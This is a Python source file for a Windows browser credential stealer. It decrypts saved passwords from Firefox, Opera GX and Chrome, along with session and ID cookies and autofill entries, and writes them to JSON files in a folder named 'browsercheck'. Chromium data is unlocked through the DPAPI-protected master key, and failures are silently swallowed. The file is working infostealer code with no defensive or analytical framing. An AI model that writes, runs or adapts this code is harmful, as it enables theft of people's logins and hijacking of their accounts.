import os
from utils import shadow_copy, decrypt, ENCODING
import shutil
import base64, json, win32crypt
from sqlite3 import connect
from utils.Mozilla import MozillaInteraction, Exit
from pythoncom import CoInitialize
from json import dump




LOCALAPPDATA = os.getenv("localappdata")
ROAMING = os.getenv("appdata")


class FireFox:
    def __init__(self, mainTempPath: str = "/") -> None:
        self.folderPath = mainTempPath + "/FireFox"
        self.path = os.path.join(ROAMING, "Mozilla", "Firefox")
        try:
            shutil.rmtree(self.folderPath)
        except Exception as e:
            ...
        os.mkdir(self.folderPath)
    

    def start(self):
        CoInitialize()
        self.getProfiles()
        count = 0
        for profile in self.profiles:
            if self.profileWork(profile): count += 1
        return count

    
    def getProfiles(self):
        profiles = os.listdir(self.path + "/Profiles")
        self.profiles = []
        for profile in profiles:
            self.profiles.append((self.path + "/Profiles/" + profile).replace("\\", "/"))
    

    def profileWork(self, profile):
        try:
            path = self.folderPath + "/" + profile.split("/")[-1]
            os.mkdir(path)
            try:
                moz = MozillaInteraction()
                moz.load_profile(profile)
                moz.authenticate(True)
                outputs = moz.decrypt_passwords()
                passjson = []
                for rrr in outputs:
                    url, username, password = rrr["url"], rrr['user'], rrr['password']
                    passjson.append({"url": url, "username": username, "password": password})

                cpath = os.path.join(profile, "cookies.sqlite")
                cookiejson = []
                cookieCon = connect(cpath, isolation_level=None, check_same_thread=False)
                cookieCur = cookieCon.cursor()
                cookieCur.execute("SELECT host, path, name, value FROM moz_cookies ORDER BY host ASC")
                for *url, name, value in cookieCur.fetchall():
                    url = f"https://{''.join(url)}"
                    if value == '' or not ("sess" in name.lower() or "id" in name.lower()): continue
                    cookiejson.append({"url": url, "name": name, "value": value})
                dump(cookiejson, open(path + "/passwords.json", "w", encoding="utf-8"))
                dump(cookiejson, open(path + "/cookies.json", "w", encoding="utf-8"))
            except Exit:
                if os.listdir(path) == []:
                    shutil.rmtree(path)
            return True
        except:
            return False


class OperaGX():
    def __init__(self, mainTempPath: str = "/") -> None:
        self.path = os.path.join(ROAMING, "Opera Software", "Opera GX Stable")
        self.localStatePath = os.path.join(self.path, "Local State")
        self.folderPath = mainTempPath + "/Opera GX"
        try:
            shutil.rmtree(self.folderPath)
        except Exception as e:
            ...
        os.mkdir(self.folderPath)
    

    def start(self):
        CoInitialize()
        self.get_secret_key()
        if not self.secret_key: return False
        self.cookieGrab()
        self.AutoFillGrab()
        self.passwordGrab()
        return 1


    def get_secret_key(self):
        try:
            with open( self.localStatePath, "r", encoding='utf-8') as f:
                local_state = f.read()
                local_state = json.loads(local_state)
            secret_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            secret_key = secret_key[5:] 
            secret_key = win32crypt.CryptUnprotectData(secret_key, None, None, None, 0)[1]
            self.secret_key = secret_key
        except:
            self.secret_key = False

    def cookieGrab(self):
        try:
            cookiejson = []
            cookiePath = os.path.join(self.path, "Network", "Cookies")
            cookieCon = connect(shadow_copy(cookiePath, self.folderPath).replace("\\" , "/"), isolation_level=None, check_same_thread=False)
            cookieCon.text_factory = bytes
            cookieCur = cookieCon.cursor()
            cookieCur.execute("SELECT host_key, path, name, encrypted_value FROM cookies ORDER BY host_key ASC")
            for *url, name, value in cookieCur.fetchall():
                url = b"".join(url).decode(ENCODING)
                value = decrypt(self.secret_key, value).decode(ENCODING)
                if value == '' or not (b"sess" in name.lower() or b"id" in name.lower()): continue
                name = name.decode(ENCODING)
                cookiejson.append({"url": url, "name": name, "value": value})
            cookieCon.close()
            os.remove(self.folderPath + "/Cookies")
            dump(cookiejson, open(self.folderPath + "/cookies.json", "w", encoding="utf-8"))
        except:
            ...


    def passwordGrab(self):
        try:
            passjson = []
            passwordsPath = os.path.join(self.path, "Login Data")
            passworsdCon = connect(shadow_copy(passwordsPath, self.folderPath).replace("\\" , "/"), isolation_level=None, check_same_thread=False)
            passworsdCon.text_factory = bytes
            passwordsCur = passworsdCon.cursor()
            passwordsCur.execute("SELECT origin_url, username_value, password_value FROM logins ORDER BY origin_url ASC")
            for url, username, epassword in passwordsCur.fetchall():
                url = url.decode(ENCODING)
                username = username.decode(ENCODING)
                password = decrypt(self.secret_key, epassword).decode(ENCODING)
                if username == '' or password == '': continue
                passjson.append({"url": url, "username": username, "password": password})
            passworsdCon.close()
            os.remove(self.folderPath + "/Login Data")
            dump(passjson, open(self.folderPath + "/passwords.json", "w", encoding="utf-8"))
        except: ...
    
    def AutoFillGrab(self):
        try:
            autojson = []
            autofillsPath = os.path.join(self.path, "Web Data")
            autofillsCon = connect(shadow_copy(autofillsPath, self.folderPath).replace("\\" , "/"), isolation_level=None, check_same_thread=False)
            autofillsCur = autofillsCon.cursor()
            autofillsCur.execute("SELECT name, value FROM autofill")
            for name, value in autofillsCur.fetchall():
                autojson.append({"name": name, "value": value})
            autofillsCon.close()
            os.remove(self.folderPath + "/Web Data")
            dump(autojson, open(self.folderPath + "/autofills.json", "w", encoding="utf-8"))
        except: ...


class Chrome():
    def __init__(self, mainTempPath: str = "/") -> None:
        self.path = os.path.join(LOCALAPPDATA, "Google", "Chrome", "User Data")
        self.localStatePath = os.path.join(self.path, "Local State")
        self.folderPath = mainTempPath + "/Chrome"
        try:
            shutil.rmtree(self.folderPath)
        except Exception as e:
            ...
        os.mkdir(self.folderPath)


    def start(self):
        self.get_secret_key()
        if not self.secret_key: return False
        self.profiles = [profile for profile in filter(lambda p: p.startswith("Profile"), os.listdir(self.path))] + ["Default"]
        count = 0
        for profile in self.profiles:
            if self.profileWork(profile): count += 1
        return count
            

    def get_secret_key(self):
        try:
            with open( self.localStatePath, "r", encoding='utf-8') as f:
                local_state = f.read()
                local_state = json.loads(local_state)
            secret_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
            secret_key = secret_key[5:] 
            secret_key = win32crypt.CryptUnprotectData(secret_key, None, None, None, 0)[1]
            self.secret_key = secret_key
        except:
            self.secret_key = False

    def profileWork(self, Profile):
        try:
            path = os.path.join(self.path, Profile)
            pfolder = self.folderPath + "/" + Profile
            os.mkdir(pfolder)
            _loginData = os.path.join(path, "Login Data")
            _loginDataforAccount = os.path.join(path, "Login Data For Account")
            _WebData = os.path.join(path, "Web Data")

            LoginDataCon = connect(shadow_copy(_loginData, pfolder).replace("\\" , "/"), isolation_level=None, check_same_thread=False); LoginDataCur = LoginDataCon.cursor()
            LoginDataforAccountCon = connect(shadow_copy(_loginDataforAccount, pfolder).replace("\\" , "/"), isolation_level=None, check_same_thread=False); LoginDataforAccountCur = LoginDataforAccountCon.cursor()
            WebDataCon = connect(shadow_copy(_WebData, pfolder).replace("\\" , "/"), isolation_level=None, check_same_thread=False); WebDataCur = WebDataCon.cursor()
            LoginDataCon.text_factory = bytes; LoginDataforAccountCon.text_factory = bytes

            passjson = []
            LoginDataCur.execute("SELECT action_url, username_value, password_value FROM logins")
            for action_url, username, epassword in LoginDataCur.fetchall():
                password = decrypt(self.secret_key, epassword).decode(ENCODING)
                url = action_url.decode(ENCODING)
                username = username.decode(ENCODING)
                line = f"{url}|{username}|{password}\n"
                if line.startswith("|") or "||" in line or not line.startswith("http"):
                    continue
                passjson.append({"url": url, "username": username, "password": password})
            LoginDataCon.close()
            os.remove(self.folderPath + "/" + Profile + "/Login Data")

            LoginDataforAccountCur.execute("SELECT action_url, username_value, password_value FROM logins")
            for action_url, username, epassword in LoginDataforAccountCur.fetchall():
                password = decrypt(self.secret_key, epassword).decode(ENCODING)
                url = action_url.decode(ENCODING)
                username = username.decode(ENCODING)
                line = f"{url}\t{username}\t{password}\n"
                if line.startswith("\t") or "\t\t" in line or not line.startswith("http"):
                    continue
                passjson.append({"url": url, "username": username, "password": password})

            dump(passjson, open(pfolder + '/passwords.json', "w", encoding="utf-8"))
            LoginDataforAccountCon.close()
            os.remove(self.folderPath + "/" + Profile + "/Login Data For Account")

            autojson = []
            WebDataCur.execute("SELECT name, value from autofill")
            for name, value in WebDataCur.fetchall():
                autojson.append({'name': name, "value": value})
            WebDataCon.close()
            dump(autojson, open(pfolder + '/autofills.json', "w", encoding="utf-8"))
            os.remove(self.folderPath + "/" + Profile + "/Web Data")
            return True
        except: return False



if __name__ == "__main__":
    Firefox = FireFox("browsercheck").start()
    operaGX = OperaGX("browsercheck").start()
    chrome = Chrome("browsercheck").start()